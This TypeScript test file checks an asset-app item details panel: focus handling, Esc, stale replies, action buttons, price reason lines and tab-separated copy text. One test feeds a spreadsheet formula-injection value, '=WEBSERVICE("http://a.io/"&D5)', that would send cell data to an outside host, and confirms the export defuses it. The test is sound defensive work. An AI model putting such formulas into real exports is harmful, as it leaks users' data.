// The item details panel (S12) on a fake client. The board comparison is in design-list.test.ts; here: opening and closing, focus,
// Esc, stale answers, the four buttons, the Copy text and the price reason lines.
// Never pass a FakeNode to assert.equal with a failing check that could walk the tree: the checks below compare strings, numbers and booleans.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { makeDom, byClass, type FakeNode, type FakeEvent } from './fakes/dom.js';
import { createDetails, detailLines, copyText, type DetailData, type DetailsClient, type DetailsEnv } from '../src/view/details.js';
import { S12 } from '../src/strings.js';
import { createIconLoader, setIcons } from '../src/view/icons.js';

const NOW = Date.UTC(2026, 10, 3, 15, 0);
const MIN = 60_000, HOUR = 3_600_000;

function fields(o: Partial<DetailData> & { cells?: Record<string, string> } = {}): DetailData {
  const cells: Record<string, string> = {
    name: 'Isogen', quantity: '92,400', price: '45', value: '4.2 M', volume: '924 m³', group: 'Mineral', category: 'Material', owner: 'Aster Quill',
    place: 'Kessra IV - Moon 3 - Sample Logistics Depot', system: 'Kessra', region: 'Sample', container: 'Ship hangar', flag: 'Cargo', single: '–', copy: '–', itemId: '1048874835329',
    ...o.cells,
  };
  return {
    row: 3, itemId: 1048874835329, typeId: 37, variant: 'icon', state: 'fresh', cells, labels: {}, titles: { value: '4,158,000 ISK' }, quantity: 92_400, single: false, copy: false,
    customName: null, owner: { holder: 0, ownerId: 9001, name: 'Aster Quill', dataAsOf: Date.UTC(2026, 10, 3, 14, 20) }, attention: false, place: null, unitVolume: 0.01,
    ...o,
    ...(o.cells ? { cells } : {}),
  } as DetailData;
}

class Client implements DetailsClient {
  asked: number[] = [];
  /** The (holder, itemId) pairs of `find`. */
  found: string[] = [];
  constructor(public reply: DetailData | null = fields()) {}
  async detail(row: number): Promise<DetailData | null> { this.asked.push(row); return this.reply; }
  async find(holder: number, itemId: number): Promise<DetailData | null> { this.found.push(`${holder}:${itemId}`); return this.reply; }
}
const env = (o: Partial<DetailsEnv> = {}): DetailsEnv => ({
  time: () => ({ basis: 'local', now: NOW, timeZone: 'UTC' }), priceFetchedAt: () => NOW - 12 * MIN, customSetAt: () => null, ...o,
});

function setup(o: { client?: DetailsClient; env?: DetailsEnv; narrow?: boolean; host?: Parameters<typeof createDetails>[1]['host'] } = {}) {
  const { doc } = makeDom();
  const body = doc.createElement('div');
  const grid = doc.createElement('button'); // the opener: a grid cell
  body.appendChild(grid);
  const details = createDetails(doc, { body, client: o.client ?? new Client(), env: o.env ?? env(), narrow: o.narrow, host: o.host });
  return { doc, body, grid, details };
}
const aside = (body: FakeNode): FakeNode | undefined => byClass(body, 'as-detail')[0];
type KeyEv = FakeEvent & { stopped?: boolean };
/** Fires a keydown on `n`; the event records `stopPropagation`. */
function press(n: FakeNode, k: string): KeyEv {
  let stopped = false;
  const e: KeyEv = n.fire('keydown', { key: k, stopPropagation() { stopped = true; } } as never);
  e.stopped = stopped;
  return e;
}
const text = (n: FakeNode): string => n.textContent;

test('open: asks the client for the row, renders the panel in the body and focuses Close details', async () => {
  const client = new Client();
  const { body, grid, details, doc } = setup({ client });
  grid.focus();
  await details.open(3);
  assert.deepEqual(client.asked, [3]);
  const a = aside(body)!;
  assert.equal(a.tagName, 'aside');
  assert.equal(a.getAttribute('aria-label'), 'Isogen');
  assert.equal(text(byClass(a, 'as-detail-h')[0]!.childNodes[1]!), 'Isogen');
  assert.equal(doc.activeElement, byClass(a, 'as-detail-x')[0]);
  assert.equal(byClass(a, 'as-detail-x')[0]!.getAttribute('aria-label'), S12.close);
  assert.equal(details.isOpen, true);
});

test('open: in the narrow sheet the focus goes to Back', async () => {
  const { body, details, doc } = setup({ narrow: true });
  await details.open(3);
  assert.equal(doc.activeElement, byClass(aside(body)!, 'as-back')[0]);
  details.setNarrow(false);
  await details.open(3);
  assert.equal(doc.activeElement, byClass(aside(body)!, 'as-detail-x')[0]);
});

test('Esc in the panel closes it, stops the key and returns the focus to the opener; the host hears about it once', async () => {
  let closed = 0;
  const { body, grid, details, doc } = setup({ host: { onClose: () => { closed++; } } });
  grid.focus();
  await details.open(3);
  const e = press(aside(body)!, 'Escape');
  assert.equal(e.defaultPrevented, true);
  assert.equal(e.stopped, true, 'the shell must not also see this Esc');
  assert.equal(aside(body), undefined);
  assert.equal(details.isOpen, false);
  assert.equal(doc.activeElement, grid);
  assert.equal(closed, 1);
  details.close();
  assert.equal(closed, 1, 'closing twice is a no-op');
});

test('Close details and Back both close; other keys do nothing', async () => {
  const { body, grid, details, doc } = setup();
  grid.focus();
  await details.open(3);
  const e = press(aside(body)!, 'ArrowDown');
  assert.equal(e.defaultPrevented, false);
  assert.ok(aside(body));
  byClass(body, 'as-detail-x')[0]!.click();
  assert.equal(aside(body), undefined);
  assert.equal(doc.activeElement, grid);
  await details.open(3);
  byClass(body, 'as-back')[0]!.click();
  assert.equal(aside(body), undefined);
});

test('opening another row replaces the panel and keeps the first opener', async () => {
  const client = new Client();
  const { body, grid, details, doc } = setup({ client });
  grid.focus();
  await details.open(3);
  client.reply = fields({ cells: { name: 'Tritanium' }, row: 4 });
  await details.open(4);
  assert.equal(byClass(body, 'as-detail').length, 1);
  assert.equal(aside(body)!.getAttribute('aria-label'), 'Tritanium');
  details.close();
  assert.equal(doc.activeElement, grid);
});

test('a reply that arrives after a newer open or a close is dropped', async () => {
  const pending: ((f: DetailData | null) => void)[] = [];
  const client: DetailsClient = { detail: () => new Promise((res) => { pending.push(res); }), find: () => new Promise((res) => { pending.push(res); }) };
  const { body, details } = setup({ client });
  const first = details.open(1);
  const second = details.open(2);
  pending[1]!(fields({ cells: { name: 'Second' } }));
  await second;
  pending[0]!(fields({ cells: { name: 'First' } }));
  await first;
  assert.equal(aside(body)!.getAttribute('aria-label'), 'Second');
  const third = details.open(3);
  details.close();
  pending[2]!(fields({ cells: { name: 'Third' } }));
  await third;
  assert.equal(aside(body), undefined, 'closed before the answer: nothing opens');
});

test('no reply (the row is gone): nothing opens', async () => {
  const { body, details } = setup({ client: new Client(null) });
  await details.open(9);
  assert.equal(aside(body), undefined);
  assert.equal(details.isOpen, false);
});

test('refresh asks again for the open item by (holder, itemId), repaints in place, and closes when the item is gone', async () => {
  const client = new Client();
  const { body, grid, details, doc } = setup({ client });
  grid.focus();
  await details.open(3);
  client.reply = fields({ cells: { quantity: '5' } });
  await details.refresh();
  assert.deepEqual(client.asked, [3], 'the row index is not asked again: it can name another item after a swap');
  assert.deepEqual(client.found, ['0:1048874835329']);
  assert.ok(text(aside(body)!).includes('5'));
  assert.equal(byClass(body, 'as-detail').length, 1);
  client.reply = null;
  await details.refresh();
  assert.equal(aside(body), undefined);
  assert.equal(doc.activeElement, grid);
  await details.refresh(); // nothing open: no ask
  assert.equal(client.found.length, 2);
});

test('refresh: the same item at another row index is still the open item (after a swap the rows moved)', async () => {
  const client = new Client();
  const { body, details } = setup({ client });
  await details.open(3);
  client.reply = fields({ row: 41 });
  await details.refresh();
  assert.equal(aside(body)!.getAttribute('aria-label'), 'Isogen');
  assert.deepEqual(client.found, ['0:1048874835329']);
});

test('refresh: an item that is gone closes the panel and the host is told, so the page can announce it', async () => {
  const hits: string[] = [];
  const client = new Client();
  const { body, details } = setup({ client, host: { onGone: () => hits.push('gone'), onClose: () => hits.push('close') } });
  await details.open(3);
  client.reply = null;
  await details.refresh();
  assert.equal(aside(body), undefined);
  assert.deepEqual(hits, ['gone', 'close']);
  // a close by the user is not "gone"
  client.reply = fields();
  await details.open(3);
  byClass(body, 'as-detail-x')[0]!.click();
  assert.deepEqual(hits, ['gone', 'close', 'close']);
});

test('refresh: a holder the panel cannot name (owner null) counts as gone', async () => {
  const client = new Client(fields({ owner: null }));
  const { body, details } = setup({ client });
  await details.open(3);
  await details.refresh();
  assert.equal(aside(body), undefined);
  assert.equal(client.found.length, 0);
});

test('the four buttons call the host with the fields', async () => {
  const hits: string[] = [];
  const f = fields();
  const { body, details } = setup({
    client: new Client(f),
    host: {
      onShowInTree: (x) => hits.push(`tree ${x.row}`), onOnlyThisItem: (x) => hits.push(`only ${x.typeId}`),
      onSetCustomPrice: (x) => hits.push(`price ${x.typeId}`), onCopy: (t, x) => hits.push(`copy ${x.row} ${t.split('\n').length}`),
    },
  });
  await details.open(3);
  const btns = byClass(byClass(body, 'as-actions')[0]!, 'as-btn');
  assert.deepEqual(btns.map(text), [S12.actions.tree, S12.actions.only, S12.actions.setPrice, S12.actions.copy]);
  btns.forEach((b) => b.click());
  assert.deepEqual(hits, ['tree 3', 'only 37', 'price 37', 'copy 3 15']);
});

test('detailLines: the fields in board order; Copy is Label<TAB>value lines', () => {
  const lines = detailLines(fields(), env());
  assert.deepEqual(lines.map((l) => l.label), Object.values(S12.fields));
  const t = copyText(fields(), env());
  assert.equal(t.split('\n')[0], 'Type\tIsogen');
  assert.ok(t.includes('\nVolume\t0.01 m³ each, 924 m³\n'));
  assert.ok(t.includes('\nPrice\t45 ISK each · Fresh · ESI average, fetched 12 min ago\n'));
  assert.ok(t.includes('\nValue\t4.2 M ISK\n'));
  assert.ok(t.endsWith('\nSynced\tData from 14:20'));
});

test('copyText: a container name that starts like a formula is marked, and a tab or line break in it does not split the line (Fable review I1)', () => {
  const t = copyText(fields({ cells: { container: '=WEBSERVICE("http://a.io/"&D5)' } }), env());
  assert.ok(t.includes('\nContainer\t\'=WEBSERVICE("http://a.io/"&D5)\n'), t);
  const u = copyText(fields({ cells: { container: 'a\tb\nc' } }), env());
  assert.ok(u.includes('\nContainer\ta b c\n'), u);
  assert.equal(u.split('\n').length, detailLines(fields(), env()).length);
});

test('the type is the name without the owner\'s name for the item', () => {
  const lines = detailLines(fields({ cells: { name: 'Mammoth "Hauler 1"' }, customName: 'Hauler 1' }), env());
  assert.equal(lines[0]!.text, 'Mammoth');
});

test('single item reads Yes or No; blueprint copy is the cell text', () => {
  const l = (o: Partial<DetailData>) => Object.fromEntries(detailLines(fields(o), env()).map((x) => [x.label, x.text]));
  assert.equal(l({ single: true })[S12.fields.single], 'Yes');
  assert.equal(l({ single: false })[S12.fields.single], S12.no);
  assert.equal(l({ copy: true, cells: { copy: 'Yes' } })[S12.fields.copy], 'Yes');
  assert.equal(l({})[S12.fields.copy], '–');
});

test('volume: each from the Worker\'s unit volume, else worked out from the total; a dash stays a dash', () => {
  const v = (o: Partial<DetailData>) => detailLines(fields(o), env()).find((x) => x.label === S12.fields.volume)!.text;
  assert.equal(v({ unitVolume: 0.01 }), '0.01 m³ each, 924 m³');
  assert.equal(v({ unitVolume: undefined }), '0.01 m³ each, 924 m³');
  assert.equal(v({ unitVolume: 3_550_000, quantity: 1, cells: { volume: '3,550,000 m³' } }), '3,550,000 m³', 'at quantity 1 the total is the whole text (owner-eye 16)');
  assert.equal(v({ unitVolume: 3_550_000, quantity: 2, cells: { volume: '7,100,000 m³' } }), '3,550,000 m³ each, 7,100,000 m³');
  assert.equal(v({ unitVolume: null, cells: { volume: '–' } }), '–');
  assert.equal(v({ unitVolume: undefined, quantity: 0, cells: { volume: '0 m³' } }), '0 m³');
});

test('price lines and reasons for the six states', () => {
  const p = (o: Partial<DetailData>, e: DetailsEnv = env()) => {
    const m = Object.fromEntries(detailLines(fields(o), e).map((x) => [x.label, x.text]));
    return [m[S12.fields.price], m[S12.fields.value]];
  };
  assert.deepEqual(p({}), ['45 ISK each · Fresh · ESI average, fetched 12 min ago', '4.2 M ISK']);
  assert.deepEqual(p({ state: 'stale' }, env({ priceFetchedAt: () => NOW - 7 * HOUR })), ['45 ISK each · Stale · ESI average, fetched 7 h ago', '4.2 M ISK']);
  assert.deepEqual(p({ state: 'fresh' }, env({ priceFetchedAt: () => NOW - 5_000 })), ['45 ISK each · Fresh · ESI average, fetched just now', '4.2 M ISK']);
  assert.deepEqual(p({ state: 'fresh' }, env({ priceFetchedAt: () => null })), ['45 ISK each · Fresh · ESI average', '4.2 M ISK']);
  assert.deepEqual(p({ state: 'estimated', cells: { price: '~1.2 M', value: '~2.4 M' } }), ['1.2 M ISK each · Estimated · ESI adjusted price: there is no average for this item', '~2.4 M ISK']);
  assert.deepEqual(p({ state: 'estimated', copy: true, cells: { price: '~0', value: '~0' } }), ['0 ISK each · Estimated · Blueprint copy: valued at 0 ISK until you set a price', '~0 ISK']);
  assert.deepEqual(p({ state: 'missing', cells: { price: '–', value: '–' }, titles: {} }), ['– · Missing · No price: ESI has none for this item', '–']);
  assert.deepEqual(p({ state: 'pending', cells: { price: '', value: '' }, titles: {} }), ['Pending · Waiting for prices', 'Pending']);
  const custom = p({ state: 'custom', cells: { price: '3.0 k', value: '54.0 M' } }, env({ customSetAt: (t, c) => (t === 37 && !c ? Date.UTC(2026, 10, 2, 14, 20) : null) }));
  assert.deepEqual(custom, ['3.0 k ISK each · Custom · Your price, set 2 Nov 14:20', '54.0 M ISK']);
});

test('times follow the basis: in the UTC basis the sentence times end in UTC', () => {
  const utc = env({ time: () => ({ basis: 'utc', now: NOW, timeZone: 'Europe/Warsaw' }) });
  const m = Object.fromEntries(detailLines(fields(), utc).map((x) => [x.label, x.text]));
  assert.equal(m[S12.fields.synced], 'Data from 14:20 UTC');
});

test('an owner with no data time reads a dash for Synced', () => {
  const m = Object.fromEntries(detailLines(fields({ owner: null }), env()).map((x) => [x.label, x.text]));
  assert.equal(m[S12.fields.synced], '–');
});

test('the panel writes text only: a name with markup stays text', async () => {
  const { body, details } = setup({ client: new Client(fields({ cells: { name: '<b>x</b>' } })) });
  await details.open(3);
  assert.equal(aside(body)!.getAttribute('aria-label'), '<b>x</b>');
  assert.equal(byClass(body, 'as-detail-h')[0]!.childNodes[1]!.childNodes[0]!.nodeType, 3);
});

test('the title carries the item picture while pictures are on, and none while they are off', async () => {
  const asked: Array<[number, string | undefined]> = [];
  setIcons(createIconLoader(async (p) => { asked.push([p.typeId, p.variant]); return 'data:image/png;base64,AA'; }));
  try {
    const on = setup({ client: new Client(fields({ typeId: 24699, variant: 'bpc' })) });
    await on.details.open(3);
    const h = byClass(aside(on.body)!, 'as-detail-h')[0]!;
    const h2 = h.childNodes.find((c) => c.tagName === 'h2')!;
    assert.equal(byClass(h2, 'as-pic').length, 1);
    assert.equal(h2.textContent, 'Isogen');
  } finally { setIcons(null); }
  const off = setup();
  await off.details.open(3);
  assert.equal(byClass(aside(off.body)!, 'as-pic').length, 0);
});
